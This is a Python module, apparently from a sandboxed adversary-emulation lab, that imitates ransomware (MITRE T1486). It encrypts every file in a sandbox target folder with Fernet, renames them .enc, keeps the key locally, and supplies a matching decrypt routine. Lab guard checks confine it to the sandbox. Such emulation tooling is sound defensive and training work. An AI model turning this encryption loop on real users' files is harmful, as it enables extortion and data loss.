"""
ransom.py — رمزنگاری قابل‌بازگشت (T1486)

فایل‌های sandbox/target را با AES (Fernet) رمز می‌کند و
کلید را در sandbox/logs/key.bin نگه می‌دارد. قابل بازگشت کامل.
"""
from pathlib import Path
from cryptography.fernet import Fernet
from . import guard, logger

log = logger.get_logger("ransom")


def encrypt_targets(target_subdir: str = "target",
                    key_path: str = "logs/key.bin") -> tuple[int, Path]:
    guard.assert_lab()
    target_dir = guard.safe_path(guard.SANDBOX_ROOT / target_subdir)
    key_file = guard.safe_path(guard.SANDBOX_ROOT / key_path)
    key_file.parent.mkdir(parents=True, exist_ok=True)

    key = Fernet.generate_key()
    key_file.write_bytes(key)
    try:
        key_file.chmod(0o600)
    except Exception:
        pass
    log.warning(f"کلید ساخته شد: {key_file}")

    f = Fernet(key)
    count = 0
    for p in sorted(target_dir.rglob("*")):
        guard._check_stop()
        if p.is_file() and not p.name.endswith(".enc") and p.name != ".gitkeep":
            data = p.read_bytes()
            p.write_bytes(f.encrypt(data))
            p.rename(p.with_name(p.name + ".enc"))
            count += 1

    log.warning(f"🔒 {count} فایل رمز شد (قابل بازگشت با کلید)")
    return count, key_file


def decrypt_targets(target_subdir: str = "target",
                    key_path: str = "logs/key.bin") -> int:
    guard.assert_lab()
    target_dir = guard.safe_path(guard.SANDBOX_ROOT / target_subdir)
    key_file = guard.safe_path(guard.SANDBOX_ROOT / key_path)
    if not key_file.exists():
        log.error("کلید پیدا نشد — رمزگشایی ممکن نیست.")
        return 0

    f = Fernet(key_file.read_bytes())
    count = 0
    for p in sorted(target_dir.rglob("*.enc")):
        data = p.read_bytes()
        p.write_bytes(f.decrypt(data))
        p.rename(p.with_name(p.name[:-4]))  # حذف .enc
        count += 1

    log.info(f"🔓 {count} فایل رمزگشایی شد")
    return count


def run(cfg: dict) -> tuple[int, Path]:
    return encrypt_targets(
        target_subdir=cfg.get("target_subdir", "target"),
        key_path=cfg.get("encrypt_key_path", "logs/key.bin"),
    )